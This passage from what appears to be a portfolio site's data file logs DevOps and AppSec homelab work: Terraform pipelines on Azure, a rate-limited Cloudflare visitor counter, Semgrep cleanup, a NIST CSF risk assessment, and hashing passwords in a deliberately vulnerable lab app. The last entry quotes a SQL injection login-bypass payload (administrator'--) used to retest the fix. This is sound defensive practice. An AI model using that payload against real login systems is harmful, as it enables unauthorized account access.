      'Debugged an auth failure: a vague "Backend initialization required" error hid the real cause further up the log: Authenticating using the Azure CLI is only supported as a User, not a Service Principal',
      "Fixed it by exporting ARM_CLIENT_ID, ARM_TENANT_ID, ARM_SUBSCRIPTION_ID, ARM_USE_OIDC=true, and ARM_OIDC_TOKEN, since AzureCLI@2's az login session does not carry over to Terraform's azurerm provider. They use separate auth chains",
      'Caught a typo (misaligned artifact: under publish:) before it ran, and flagged the tfsec curl | bash install with a ponytail: comment so the shortcut is on record',
      'End state: terraform plan -out=tfplan runs against real remote state, and the plan file publishes as a pipeline artifact for the next stage to consume unchanged',
    ],
    body: [
      'Built the Plan stage today, the biggest one so far and the first to touch real Azure resources rather than pipeline scaffolding.',
      "I bootstrapped state first: a standalone rg-tfstate resource group, storage account, and blob container to hold Terraform's state, kept separate from the landing zone resources and created by hand with az cli. Terraform can't create the storage it needs to hold its own state, so that storage has to exist first. Then I set up a service connection (azure-landing-zone-connection) using workload identity federation, so the pipeline gets a short-lived federated token per run instead of a stored secret.",
      'The auth debugging took the longest. The first run failed with a vague "Backend initialization required" error, and the actual cause sat higher in the log: Authenticating using the Azure CLI is only supported as a User, not a Service Principal. When AzureCLI@2 logs in via az login, it does not hand that session to Terraform\'s azurerm provider or backend; they use separate auth mechanisms. I fixed it by exporting ARM_CLIENT_ID, ARM_TENANT_ID, ARM_SUBSCRIPTION_ID, ARM_USE_OIDC=true, and ARM_OIDC_TOKEN from the variables ADO exposes via addSpnToEnvironment: true. Next time I will check which auth chain a tool uses before assuming a logged-in CLI covers it.',
      'I also caught a misaligned artifact: under publish: before it ran, and flagged the tfsec curl | bash install with a ponytail: comment so the shortcut is on record.',
      'terraform plan -out=tfplan now runs against real remote state, and the plan file publishes as a pipeline artifact for the next stage to consume unchanged.',
    ],
    screenshots: [
      'SecureAzureLandingZone/SALZ8.webp',
      'SecureAzureLandingZone/SALZ9.webp',
    ],
    links: [
      {
        label: 'terraform plan output artifact',
        url: '/salz-plan-stage.tfplan',
      },
    ],
    tools: ['Azure DevOps', 'Terraform', 'Azure CLI', 'OIDC', 'YAML'],
    tags: [
      'Secure Azure Landing Zone',
      'Azure DevOps',
      'CI/CD pipeline',
      'Terraform',
      'OIDC',
      'workload identity federation',
    ],
  },
  {
    id: 'visitor-map-entry-1-build-and-rate-limit',
    date: '2026-09-23',
    category: 'Portfolio Site',
    milestone: true,
    title: 'Small feature, first backend: a visitor map with a rate limit',
    workedOn: [
      'Added an anonymous, country-level visitor counter - a Cloudflare Worker plus a KV namespace, called from the portfolio on page load. First real backend this site has had',
      'Fixed a CORS bug (Worker only allowed the production origin, so local dev was locked out) and a map-library bug (its color scale collapses to one flat color when only one country has data yet)',
      'Pulled it out of the main nav in favour of a small corner badge on the homepage that links through to the full map - a whole tab felt like too much for a visitor counter',
      'Security-reviewed the finished feature and found one real gap: POST /visit had no rate limiting, so it could be curled directly and the counter inflated regardless of CORS',
      "Closed it with Cloudflare's native Rate Limiting binding (10 req/60s per IP) instead of hand-rolling one, and proved it works: 14 requests in a row, 429s from the 11th on",
    ],
    body: [
      "This is a small feature, and also the site's first actual backend; everything else is static. A Cloudflare Worker plus KV holds the counters, called from the frontend and separate from the GitHub Pages deploy.",
      'I hit two real bugs. CORS locked out local dev until I made the Worker reflect the request origin against an allowlist. The map library paints every country the same colour when only one has data, because its min/max scale collapses to one value; I wrote my own styleFunction instead of using the default.',
      "I security-reviewed it even though it's small, and the review found the one real gap: no rate limit on the write endpoint. CORS is a browser-only restriction, so a direct curl loop skips it. I fixed it with Cloudflare's own binding, then checked that it throttles.",
    ],
    tools: [
      'Cloudflare Workers',
      'Cloudflare KV',
      'React',
      'TypeScript',
      'Wrangler',
    ],
    tags: [
      'Visitor Map',
      'Cloudflare Workers',
      'CORS',
      'rate limiting',
      'privacy by design',
      'security review',
    ],
    links: [
      {
        label: 'Live on the site',
        url: 'https://charlesgoodsir.com/visitors',
      },
      {
        label: 'Risk assessment for this feature',
        url: 'https://charlesgoodsir.com/visitors/risk-assessment',
      },
    ],
  },
  {
    id: 'appsec-homelab-entry-21-azure-pipelines-lan-self-hosted-agent',
    date: '2026-09-19',
    category: 'AppSec Homelab',
    milestone: true,
    title:
      'Getting Azure Pipelines fully working: LAN reachability and a self-hosted agent',
    workedOn: [
      'Fixed the SAST stage: switched Semgrep from a job-level container to a plain docker run (matching gitleaks and Trivy), then dropped SEMGREP_APP_TOKEN, which forces "logged in" mode and conflicts with passing explicit --config rulesets',
      'Cleared 66 of 72 Semgrep findings as false positives: it was scanning committed ZAP HTML reports for "plaintext http links" inside their own reference text, fixed with a .semgrepignore for dast/',
      'Fixed the 6 remaining real findings: a Dockerfile running as root, a missing Dependabot cooldown period, an unpinned Terraform TLS setting, and one nginx Host-header finding reviewed and suppressed with a nosemgrep comment, since the backend never reads that header',
      'Added Dependabot update grouping so weekly runs produce one PR per ecosystem instead of a dozen',
      'Found the real blocker on the deploy stage: Azure hosted agents run on the public internet and cannot reach a private LAN address, full stop',
      'Fixed it by installing a self-hosted Azure Pipelines agent on the mini PC itself, so the deploy job runs from inside the LAN with plain docker compose and zap-baseline.py, no SSH/SCP or secure-file key management needed',
      "Chased three bugs that came with it: a stale manually-deployed container claiming the compose project's container names, ZAP unable to reach localhost:8080 because a container's localhost is its own network namespace (fixed with --network host), and the backend crash-looping on SQLite Error 14 because an earlier hardening change (non-root container user) broke write access to the database directory",
      'Ran a second-pass security review once everything was green: confirmed the self-hosted agent has root-equivalent access to the mini PC (expected for any self-hosted runner, not a flaw, but worth being precise about), confirmed the old SSH deploy key is fully revoked, and flagged checking whether the public repo requires approval before a fork PR gets free compute',
    ],
    body: [
      'Every stage of the new Azure Pipelines setup surfaced its own real failure once it actually ran.',
      'The SAST stage broke twice: Azure\'s job-level container: mechanism could not run the semgrep/semgrep image, fixed by switching to a plain docker run like gitleaks and Trivy already used; then Semgrep itself refused to run, since a set SEMGREP_APP_TOKEN forces "logged in" mode, which conflicts with passing explicit --config rulesets. Dropped the token, since the goal is specific OWASP rulesets, not org-managed policies. That surfaced 72 findings, 66 of them false positives from Semgrep scanning committed ZAP HTML reports for "plaintext http links" in their own reference text - cleared with a .semgrepignore for dast/. The remaining six were genuine, including one nginx Host-header finding suppressed with a nosemgrep comment explaining why the backend never reads that header.',
      "The deploy stage was the real lesson. Azure's hosted agents run on the public internet and cannot reach a private LAN address, full stop, regardless of IP or SSH key config. The fix was a self-hosted Azure Pipelines agent on the mini PC itself, so the deploy job runs from inside the LAN with plain docker compose and zap-baseline.py, no more SSH/SCP or secure-file key management.",
      "That brought three more bugs: a stale manually-deployed container holding the compose project's container names; ZAP unable to reach localhost:8080 because a container's localhost is its own network namespace, fixed with --network host; and the backend crash-looping on SQLite Error 14, caused by an earlier hardening change (non-root container user) that broke write access to the database directory.",
      'Once everything passed, I went back through with a second, security-focused pass, since a green pipeline and an explainable trust model are different bars. That confirmed the self-hosted agent has root-equivalent access to the mini PC (expected for any self-hosted runner, worth stating rather than glossing over), confirmed the old SSH deploy key is fully revoked, and turned up one thing still to check: whether the public repo requires approval before a fork PR gets free compute.',
    ],
    screenshots: [
      'Homelab/HomeLabAzurePipelines2.webp',
      'Homelab/HomeLabAzurePipelines3.webp',
      'Homelab/HomeLabAzurePipelines4.webp',
      'Homelab/HomeLabAzurePipelines5.webp',
    ],
    links: [
      {
        label: 'Semgrep initial scan (72 findings, before cleanup)',
        url: '/semgrep-initial-scan.sarif',
      },
      {
        label: 'Semgrep final scan (reviewed nginx finding)',
        url: '/semgrep-final-scan.sarif',
      },
      {
        label: 'ZAP baseline report, from the self-hosted deploy stage',
        url: '/zap-baseline-report.html',
      },
    ],
    tools: ['Azure Pipelines', 'Semgrep', 'ZAP', 'Docker', 'Dependabot'],
    tags: [
      'AppSec homelab',
      'Azure Pipelines',
      'CI/CD pipeline',
      'self-hosted agent',
      'SAST',
    ],
  },
  {
    id: 'appsec-homelab-entry-20-azure-pipelines-migration-dependabot-gap',
    date: '2026-09-19',
    category: 'AppSec Homelab',
    milestone: true,
    title: 'Migrating to Azure Pipelines, and finding a silent Dependabot gap',
    workedOn: [
      'Migrated the homelab CI/CD pipeline from GitHub Actions to Azure Pipelines, porting all eight jobs: secret scan, SAST, build, dependency scan, test, container scan, staged deploy, summary',
      'Translated the core concepts, not the syntax: jobs became stages containing jobs, secrets.X became a Library variable group, the SSH deploy key became a secure file, and the required-reviewer gate became an Environment approval check',
      'Fixed a real pipeline bug: Azure Pipelines needs a container declared under resources.containers rather than referenced inline',
      'The dependency-scan stage flagged a high-severity vulnerability in a transitive package, SQLitePCLRaw.lib.e_sqlite3, via Microsoft.EntityFrameworkCore.Sqlite',
      'That led to a bigger find: 12 stale Dependabot branches with fixes ready but no PRs ever opened, across NuGet, npm, and GitHub Actions',
      'Root cause: default_workflow_permissions was set to read, with PR creation disabled, so Dependabot could create update branches but never open a PR',
      'Fixed the permission, deleted the 12 stale branches so Dependabot rebuilds them with real PRs, and fixed the EF Core vulnerability directly',
    ],
    body: [
      'With the Terraform/Azure work done, I wanted the homelab CI/CD pipeline running on Azure Pipelines instead of GitHub Actions - a better fit for the DevOps roles I am targeting, and worth having alongside the AWS-flavoured GitHub Actions setup.',
      "It was not a copy-paste job. Azure Pipelines and GitHub Actions share the same underlying ideas - jobs, stages, dependencies - but the syntax barely overlaps. GitHub's jobs became Azure's stages containing jobs; secrets.X became a Library variable group referenced as $(X); the SSH deploy key became a secure file downloaded at runtime; the required-reviewer gate had to be rebuilt as an Environment approval check. Porting all eight jobs meant understanding what each step actually did, not translating it line by line.",
      'The first run surfaced two failures. One was a real YAML bug: Azure Pipelines wants a container declared under resources.containers rather than referenced inline, so the Semgrep job could not find its image. Straightforward once I understood the schema difference.',
      'The second was more interesting. The dependency-scan stage caught a high-severity vulnerability in a transitive package, SQLitePCLRaw.lib.e_sqlite3, pulled in via Microsoft.EntityFrameworkCore.Sqlite. That led me to notice something Dependabot should have caught already: a branch existed with the exact fix, Microsoft.EntityFrameworkCore.Sqlite-9.0.20, but no PR had ever been opened for it. The repo had 12 such orphaned branches across NuGet, npm, and GitHub Actions.',
      'The repo\'s Actions permissions API showed why: default_workflow_permissions was set to read, with PR creation disabled. Dependabot uses the same repo-level permission gate as GitHub Actions to open PRs, so it had been creating update branches every week and stopping there. I flipped "Allow GitHub Actions to create and approve pull requests" in Settings, deleted the 12 stale branches so Dependabot rebuilds them with real PRs on its next run, and fixed the EF Core vulnerability directly.',
      'Dependabot had been running for weeks without a single update reaching review. The pipeline caught the vulnerability it introduced; the permissions setting is what let 12 fixes sit unopened.',
    ],
    screenshots: ['Homelab/HomeLabAzurePipelines1.webp'],
    tools: ['Azure Pipelines', 'GitHub Actions', 'Dependabot', 'YAML'],
    tags: [
      'AppSec homelab',
      'Azure Pipelines',
      'CI/CD pipeline',
      'dependency scanning',
      'supply chain security',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-4-security-scan-tfsec',
    date: '2026-09-18',
    category: 'Secure Azure Landing Zone',
    title: 'Azure DevOps pipeline: SecurityScan stage with tfsec',
    workedOn: [
      'Added a SecurityScan stage, dependsOn: Validate, so it only runs after validation passes',
      "Chose tfsec over Checkov: a single lightweight binary, the same download-a-release-and-run pattern as the Terraform install in stage 1, and purpose-built for Azure IaC rather than Checkov's heavier multi-cloud/compliance scope",
      'Hit one bug before it ran clean: a missing line break collapsed bash and tfsec terraform/ into a single garbled command (bashtfsec)',
      'Same root cause as the earlier curl wrapping issue - pasted or edited YAML script blocks are plain shell text, and a lost newline merges two commands into one broken one',
      'main.tf has no real resource blocks yet, so tfsec found nothing to flag - the stage proves the mechanism works but catches nothing real until azurerm_* resources exist',
      "Noted for later: install uses curl | bash from tfsec's install script with no version pin or checksum - fine for a personal pipeline, but a real production setup should pin an exact tfsec release and verify a checksum rather than trust a mutable script at run time",
    ],
    body: [
      'Added a SecurityScan stage, dependsOn: Validate, so it only runs once validation passes.',
      'Chose tfsec over Checkov. tfsec is a single lightweight binary - the same download-a-release-and-run pattern as the Terraform install in stage 1 - and purpose-built for Azure IaC. Checkov is heavier, general-purpose, multi-cloud and compliance-focused, more than this pipeline needs right now.',
      'Hit one bug before the stage ran clean: a missing line break collapsed bash and tfsec terraform/ into a single garbled command, bashtfsec. Same root cause as the earlier curl wrapping issue - pasted or edited YAML script blocks are plain shell text, and a lost newline merges two commands into one broken one.',
      'main.tf still has no real resource blocks, so tfsec found nothing to flag. The stage proves the mechanism works; it will not catch anything real until actual azurerm_* resources exist.',
      "Shortcut noted for later: install uses curl | bash from tfsec's install script, with no version pin or checksum. Fine for a personal, learning pipeline. A real production setup should pin an exact tfsec release and verify a checksum instead of trusting a mutable script at run time.",
    ],
    screenshots: [
      'SecureAzureLandingZone/SALZ6.webp',
      'SecureAzureLandingZone/SALZ7.webp',
    ],
    tools: ['Azure DevOps', 'Terraform', 'tfsec', 'YAML'],
    tags: [
      'Secure Azure Landing Zone',
      'Azure DevOps',
      'CI/CD pipeline',
      'Terraform',
      'tfsec',
      'infrastructure as code',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-3-init-validate-complete',
    date: '2026-09-18',
    category: 'Secure Azure Landing Zone',
    milestone: true,
    title: 'Azure DevOps pipeline: Validate stage complete',
    workedOn: [
      'Added the final two steps: terraform init -backend=false and terraform validate',
      "Chose -backend=false on purpose - the remote state backend isn't configured yet (backend.tf is still a TODO), and validate-time init only needs providers resolved, not a working backend or state lock",
      'Pipeline ran clean end to end',
      'main.tf is still just TODO comments with no real resource blocks, so validate passes on an empty config with nothing to check - the mechanism works, but checks nothing meaningful yet',
      'Validate stage is now complete: install Terraform → fmt -check → init -backend=false → validate, all gated on a clean agent workspace after fixing the earlier directory collision bug',
      'Next: Stage 2, the security scan (tfsec or Checkov)',
    ],
    body: [
      'Added the last two steps in the Validate stage: terraform init -backend=false and terraform validate.',
      "-backend=false is a deliberate choice. The remote state backend isn't configured yet - backend.tf is still a TODO - and validate-time init only needs providers resolved, not a working backend or a state lock.",
      "The pipeline ran clean end to end. main.tf is still just TODO comments with no real resource blocks, so validate passes on an empty config with nothing to check. The mechanism works; it isn't checking anything meaningful yet. That changes once real azurerm_* resources go in.",
      'Validate stage is complete: install Terraform → fmt -check → init -backend=false → validate, all gated on a clean agent workspace after fixing the directory collision bug from the previous entry.',
      'Next: Stage 2, the security scan, with tfsec or Checkov.',
    ],
    screenshots: [
      'SecureAzureLandingZone/SALZ4.webp',
      'SecureAzureLandingZone/SALZ5.webp',
    ],
    tools: ['Azure DevOps', 'Terraform', 'YAML'],
    tags: [
      'Secure Azure Landing Zone',
      'Azure DevOps',
      'CI/CD pipeline',
      'Terraform',
      'infrastructure as code',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-2-fmt-check-directory-collision',
    date: '2026-09-18',
    category: 'Secure Azure Landing Zone',
    title:
      'Azure DevOps pipeline: terraform fmt -check deletes its own source folder',
    workedOn: [
      'Added a terraform fmt -check -diff step, scoped to workingDirectory: terraform',
      'It failed with Not found workingDirectory: /home/vsts/work/1/s/terraform. First checked remotes, branches, and service connections - all fine',
      "Cause: the Install Terraform script's rm -rf terraform terraform.zip ran at the checkout root, where my repo's own terraform/ source folder lives, and deleted the source before the fmt step ran",
      'Fixed by installing Terraform inside its own tf-install/ subdirectory, so the install and cleanup logic can no longer touch checked-out source',
      "Also lost a fix by editing the pipeline YAML in ADO's web editor while the same file was open locally: that editor commits straight to main and overwrote the uncommitted local edit",
    ],
    body: [
      'Added terraform fmt -check -diff, scoped to workingDirectory: terraform. It failed: Not found workingDirectory: /home/vsts/work/1/s/terraform. Checked remotes, branches, and service connections first, assuming a GitHub or ADO connection problem. All fine.',
      "The Install Terraform script's rm -rf terraform terraform.zip ran at the checkout root - the same directory my repo's own terraform/ source folder lives in. The downloaded Terraform binary was named terraform, colliding with the source directory of the same name. That rm -rf deleted my source folder before the next step ran.",
      'Fixed by installing Terraform inside its own tf-install/ subdirectory instead of the repo root, so the install and cleanup logic can no longer touch checked-out source files.',
      "Also lost a fix by editing the pipeline YAML in ADO's built-in editor while the same file was open locally. ADO's editor commits straight to main and overwrote the uncommitted local edit; had to redo the fix.",
      'A downloaded artifact and a real source folder sharing a directory name is a classic self-inflicted CI bug. Anything you download and clean up belongs in its own subdirectory, never the checkout root.',
    ],
    screenshots: ['SecureAzureLandingZone/SALZ3.webp'],
    tools: ['Azure DevOps', 'Terraform', 'YAML'],
    tags: [
      'Secure Azure Landing Zone',
      'Azure DevOps',
      'CI/CD pipeline',
      'Terraform',
      'infrastructure as code',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-1-validate-stage',
    date: '2026-09-17',
    category: 'Secure Azure Landing Zone',
    milestone: true,
    title: 'Azure DevOps pipeline: Validate stage, installing Terraform',
    workedOn: [
      'Started a new project, secure-azure-landing-zone, with the CI pipeline before writing much Terraform: a Validate stage first, to catch mistakes before they touch real infrastructure',
      'Set up an Azure DevOps org from scratch, separate from the Azure Portal account the resources live in',
      'Installed Terraform on the pipeline agent with a plain curl + unzip script rather than the marketplace TerraformInstaller task',
      'Diagnosed a pipeline that hung on the Install Terraform step: unzip was waiting on an interactive overwrite prompt, and a hosted agent has no stdin to answer it',
      'Fixed that with unzip -o, then hit a second failure: cannot delete old terraform: Is a directory. A stray terraform directory from the failed run was left in the workspace, and unzip can overwrite a file but not a directory',
      'Fixed it by wiping the workspace (rm -rf terraform terraform.zip) at the top of the script, before anything else runs',
      'Caught a YAML formatting mistake: a pasted curl command with a stray line break split into two broken shell commands, since line breaks in a script: | block are command boundaries unless escaped with \\',
      'terraform -version now prints Terraform v1.9.8 cleanly on every run, regardless of the state the agent workspace was left in',
      'Next: terraform fmt -check and terraform init -backend=false',
    ],
    body: [
      'New project: secure-azure-landing-zone, starting with the CI pipeline before writing much Terraform. Setting up the Azure DevOps org was a reminder that Azure Portal (where cloud resources live) and Azure DevOps (where pipelines and repos live) are separate products from the same vendor, connected later through a Service Connection.',
      'For installing Terraform on the agent, chose the plain-script approach - curl the release, unzip it - over the marketplace TerraformInstaller task, so it is visible what actually happens on the agent.',
      'That surfaced three bugs. First, the pipeline hung: unzip was waiting on an interactive overwrite prompt left over from a re-run, and a hosted agent has no stdin to answer it. Fixed with unzip -o.',
      'Second, the next run failed differently: cannot delete old terraform: Is a directory. A previous failed run had left a stray terraform directory in the workspace, and unzip -o can overwrite a file, not a directory. Fixed by adding rm -rf terraform terraform.zip to the top of the script, so a hosted agent reused across retries always starts from a clean slate rather than an assumed one.',
      'Third, a smaller one: the curl command, pasted into the YAML script: | block, picked up a stray line break and split into two broken shell commands. Inside a script: | block, every line break is a command boundary unless continued with a trailing \\.',
      'With all three fixed, terraform -version prints Terraform v1.9.8 on every run, regardless of the state a previous run left the workspace in. Next: terraform fmt -check and terraform init -backend=false.',
    ],
    screenshots: [
      'SecureAzureLandingZone/SALZ1.webp',
      'SecureAzureLandingZone/SALZ2.webp',
    ],
    tools: ['Azure DevOps', 'Terraform', 'YAML'],
    tags: [
      'Secure Azure Landing Zone',
      'Azure DevOps',
      'CI/CD pipeline',
      'Terraform',
      'infrastructure as code',
    ],
  },
  {
    id: 'appsec-homelab-entry-19-terraform-azure-deploy',
    date: '2026-09-17',
    category: 'AppSec Homelab',
    milestone: true,
    title: 'Terraform + Azure: my first real IaC deployment',
    workedOn: [
      'Ran the first Terraform deployment against Azure: terraform plan then terraform apply, standing up a resource group and a storage account in australiaeast',
      'Authenticated through the Azure CLI rather than hardcoding credentials into the Terraform config',
      "Diagnosed a second toolchain issue after yesterday's Homebrew/Rosetta fix: a text editor auto-wrapping .tf files mid-line, breaking Terraform's HCL parser",
      'Confirmed the deployment in the Azure portal and the activity log: the storage account and resource group both created and visible',
      'Next: document the before/after in the repo, then terraform destroy - this was a scoped exercise, not infrastructure I need running long-term',
    ],
    body: [
      'Until now, everything in my AppSec homelab was stood up manually: clone the repo, docker compose up -d --build, done. It works, but the setup only exists in my shell history. Nothing shows what is about to change before it happens, and there is no clean way to tear it down.',
      'This phase called for a real example of Infrastructure as Code alongside the vulnerability work: DevSecOps means finding and fixing bugs, and it also means provisioning infrastructure properly.',
      'Set up Terraform against a free-tier Azure subscription, authenticating through the Azure CLI instead of hardcoding credentials into the config. The build was two resources: a resource group and a storage account inside it, defined in .tf files.',
      'Yesterday\'s Apple-Silicon-vs-Intel-Homebrew issue was sorted, but a second bug turned up: a text editor auto-wrapping the .tf files mid-line, which broke Terraform\'s HCL parser (resource "azurerm_storage_account" and "main" { split across two lines). Infrastructure-as-code is still code, syntax errors included.',
      'With the config clean, terraform plan showed what it was about to create - the resource group, then the storage account with every default and computed attribute - before anything was committed. terraform apply stood both resources up in australiaeast in under two minutes.',
      'The plan/apply split is the difference from Docker Compose, where a command just runs and you see what happens. Here, I got a diff of intended changes before Azure was touched, and a lockfile pinning the provider version so the build is reproducible on another machine.',
      'Confirmed it in the Azure portal and the activity log: stappsechomelab5791 under rg-appsec-homelab in Australia East, with the activity log listing every create and update operation Terraform ran to get there.',
      'Next: document this before/after in the repo, then run terraform destroy. This was a scoped exercise for the portfolio, not infrastructure I need running long-term, so it comes down once it is captured.',
    ],
    screenshots: [
      'Homelab/HomeLabTerraform1.webp',
      'Homelab/HomeLabTerraform2.webp',
    ],
    tools: ['Terraform', 'Azure CLI', 'Azure'],
    tags: [
      'AppSec homelab',
      'Terraform',
      'Azure',
      'DevOps',
      'infrastructure as code',
    ],
    links: [
      {
        label: 'appsec-homelab repo',
        url: 'https://github.com/charles-goodsir/appsec-homelab',
      },
    ],
  },
  {
    id: 'appsec-homelab-entry-18-azure-terraform-setup',
    date: '2026-09-16',
    category: 'AppSec Homelab',
    title: 'Setting up Terraform and Azure CLI for the first IaC piece',
    workedOn: [
      'Started Phase 3 of the homelab roadmap: a small Terraform-managed Azure resource, to close the most commonly-flagged skill gap in DevOps job postings',
      "Disabled the GitHub Actions workflow via the repo UI while this phase is in progress, so CI isn't running against a repo that isn't changing",
      "Hit a real environment problem installing Azure CLI: discovered Homebrew was running as an Intel (x86_64) install under Rosetta on what is actually an Apple Silicon Mac, which broke from-source builds of azure-cli's dependencies",
      'Installed native arm64 Homebrew alongside the old one, moved Terraform and Azure CLI onto it, confirmed both with file (real arm64 binaries) rather than trusting a stale build tag in terraform --version',
      'Signed up for an Azure free-tier subscription, authenticated the CLI with az login, confirmed the subscription is active and default',
      'Scaffolded the actual Terraform project: a providers.tf for the azurerm provider, ran terraform init, and fixed a real gitignore mistake before the first commit',
    ],
    body: [
      'Picked Azure over the mini-PC/Docker option for the Terraform piece, since actual DevOps postings mean cloud infrastructure when they say Terraform, not local containers. Storage account is the target: small, free-tier friendly, and simple enough to understand every line rather than copy a template.',
      "Before any of the Terraform work, disabled the GitHub Actions workflow from the repo's Actions tab. No reason to keep the nightly cron and push-triggered scans running against a repo that's about to sit still for a phase that has nothing to do with the app itself.",
      'Installing Azure CLI turned into its own debugging exercise. brew install azure-cli failed compiling one of its dependencies with "C compiler cannot create executables" - looked like a broken toolchain at first, but manual clang test-compiles showed the compiler itself was fine. The real issue: Homebrew was installed at the old Intel-only location (/usr/local) and running via Rosetta on what is actually an Apple Silicon Mac, so its build scripts kept targeting x86_64 with no real x86_64 toolchain behind them. Rosetta itself turned out to be broken too - "Bad CPU type in executable" on Homebrew\'s own bundled Ruby, likely from a Command Line Tools reinstall - and fixing that with softwareupdate --install-rosetta got brew running again but left the original compile failure untouched, confirming the architecture mismatch was the real root cause, not a broken toolchain.',
      "Fixed it properly rather than patching around it: installed native arm64 Homebrew at /opt/homebrew, pointed the shell at it via .zprofile, and reinstalled azure-cli and terraform through that instead. Confirmed with file on the actual binaries that they're real arm64 executables, since terraform --version stubbornly still prints darwin_amd64 - that turned out to be a static build tag from HashiCorp's release process, not a reflection of what's actually running.",
      'Signed up for an Azure free-tier account, authenticated via az login, and confirmed a subscription active and set as default. Then scaffolded the Terraform project itself: providers.tf declaring the azurerm provider, terraform init to pull the provider plugin down. First .gitignore draft ignored .terraform.lock.hcl, which is backwards - that lock file pins the exact provider version for reproducibility and should be committed, only the .terraform/ cache and state files should be ignored. Fixed before the first commit rather than after.',
      "Good reminder from this session: half the actual work in DevOps tooling is the environment underneath the tool, not the tool itself. The Terraform config is three lines so far. Getting to the point where it could even run took working through an architecture mismatch most tutorials never mention, because most people aren't running an Intel Homebrew install on Apple Silicon by accident.",
    ],
    tools: ['Terraform', 'Azure CLI', 'Homebrew'],
    tags: [
      'AppSec homelab',
      'Terraform',
      'Azure',
      'DevOps',
      'infrastructure as code',
      'toolchain debugging',
    ],
    links: [
      {
        label: 'appsec-homelab repo',
        url: 'https://github.com/charles-goodsir/appsec-homelab',
      },
    ],
  },
  {
    id: 'appsec-homelab-entry-17-risk-assessment',
    date: '2026-09-16',
    category: 'AppSec Homelab',
    title:
      'A lightweight risk assessment of the homelab, mapped to NIST CSF 2.0',
    workedOn: [
      "Wrote a lightweight risk assessment of the whole homelab environment (mini PC, vulnerable app, CI/CD pipeline, GitHub repo), structured around five of NIST CSF 2.0's six functions",
      'Listed the actual assets and threats, rated each by likelihood and impact, and mapped the controls already built - SSH hardening, ufw, fail2ban, SAST/secrets/DAST, SHA-pinned Actions - against Identify/Protect/Detect/Respond/Recover',
      'Flagged the real gaps rather than skipping them: no patch cadence on the mini PC, no Recover function in practice, no network segmentation',
    ],
    body: [
      "Stepped back from the hands-on exploit-and-fix work today to write a lightweight risk assessment of the whole homelab: the mini PC, the vulnerable app, the CI/CD pipeline, and the GitHub repo housing it. Structured it around five of NIST CSF 2.0's six functions - Identify, Protect, Detect, Respond, Recover, leaving out Govern - since that's the framework most of the AppSec and GRC job specs I'm reading name directly.",
      'The point was not to invent controls to document. Everything under Protect and Detect is stuff already built over the last few weeks - SSH key auth, ufw, fail2ban, Semgrep/gitleaks/ZAP in the pipeline, SHA-pinned Actions - mapped after the fact onto a standard structure instead of left as a loose pile of homelab tasks.',
      'Recover came back mostly empty, and I left it that way rather than padding it out. There is no backup or disaster-recovery process for the mini PC, which is a real gap on paper and a non-issue in practice since there is no production data to lose. Writing that down as a gap felt like the more honest version of the exercise than skipping the section.',
      'This is the part of the job I have not had much reason to practice day to day: taking real technical controls and describing them the way a risk register would, rather than the way an engineer would. Worth doing on purpose rather than meeting it for the first time in an actual GRC role.',
    ],
    tags: ['AppSec homelab', 'risk assessment', 'NIST CSF', 'GRC'],
    links: [
      {
        label: 'appsec-homelab repo',
        url: 'https://github.com/charles-goodsir/appsec-homelab/blob/main/homelab-risk-assessment.md',
      },
    ],
  },
  {
    id: 'appsec-homelab-entry-16-plaintext-password-fix',
    date: '2026-09-16',
    category: 'AppSec Homelab',
    milestone: true,
    title: 'Fixing plaintext password storage - the last seeded vulnerability',
    workedOn: [
      'Fixed the last of the four seeded vulnerabilities: plaintext password storage in the User model and SeedData',
      "Renamed the Password column to PasswordHash and switched to Microsoft.AspNetCore.Identity's PasswordHasher<User> for salted PBKDF2 hashing",
      'Rewrote AuthController.cs login to look up by username only, then verify the submitted password against the stored hash in C# instead of comparing plaintext in SQL',
      'Worked through three real compile/runtime errors along the way rather than getting a working version handed to me: statements nested inside an AddRange() call, a missing fallthrough return, and a stale SQLite database that still had the old schema',
      "Re-tested: correct login still works, a wrong password now correctly fails, and the SQLi payload from the login bypass fix still fails - confirming the parameterized query wasn't affected by the password-check rewrite",
    ],
    body: [
      'Last of the four seeded bugs. This one is different in kind from the other three - not an injection flaw with a clever payload, but a cryptographic failure: the User model stored Password as a raw string, and the login query checked it with Password = @Password. A leaked database would have handed over every credential in plain text, and since people reuse passwords, that kind of leak cascades well beyond this one app.',
      "Worked through this one myself rather than having the fix handed to me, which meant hitting the errors instead of skipping past them. First one: renamed the model property to PasswordHash and started building the seed data, but put the hasher setup and hash assignments as loose statements at the top of the file, outside any method - that doesn't compile in a file that also declares a class. Moved it inside SeedData.Initialize(), inside the existing if (!db.Users.Any()) gate, right where the old plaintext User objects were built.",
      'Second error: those same setup lines ended up nested inside the parentheses of db.Users.AddRange(...), as if they were arguments to the call. AddRange takes finished objects, not statements. Pulled the hasher/admin/wiener setup out as their own lines before the call, then AddRange(admin, wiener) just took the two ready objects.',
      'Third one was in AuthController.cs. The old query checked username and password together in one WHERE clause, which cannot work once the password column holds a salted hash - the same password hashes differently every time, so there is no way to compare it with SQL\'s =. Rewrote the query to look up by username only, pulled the stored hash out of the reader, and used PasswordHasher<User>.VerifyHashedPassword to check the submitted password against it in C#. First pass at this still left a dangling @Password parameter bound to a query that no longer referenced it, a missing semicolon and an unbalanced Ok(...) call, and the one that stopped it compiling: no return statement for the case where reader.Read() finds no matching username at all. IActionResult has to return something on every path through the method; added a single return Unauthorized(...) after the if block, covering both "user does not exist" and "user exists but password is wrong" with one line instead of two, which also avoids leaking which case it was.',
      'Once it compiled, the real gotcha was runtime, not code: SQLite Error 1: no such column: PasswordHash. This app creates its schema with EnsureCreated(), not EF migrations, and EnsureCreated only builds the database if the file does not already exist - it will never alter an existing database to match a changed model. The old appseclab.db was still sitting there with the original Password column, so the app kept using it. Deleting it once was not enough either, because SQLite in WAL mode keeps -shm and -wal side files alongside the main database file, and those can carry stale state back in on reconnect. Stopped the backend, deleted appseclab.db, appseclab.db-shm, and appseclab.db-wal together, and restarted - a completely fresh database built from the current model, PasswordHash column included.',
      "Re-tested the same way as the other three fixes: correct credentials (administrator / admin123) log in, a wrong password returns 401, and the SQL injection payload from the login-bypass fix (administrator'-- with any password) still returns invalid credentials - confirming the parameterized query underneath wasn't disturbed by rewriting the password-check logic on top of it. Checked the raw data too: SELECT Username, PasswordHash FROM Users now shows long hashed blobs instead of admin123 and peter in plain text.",
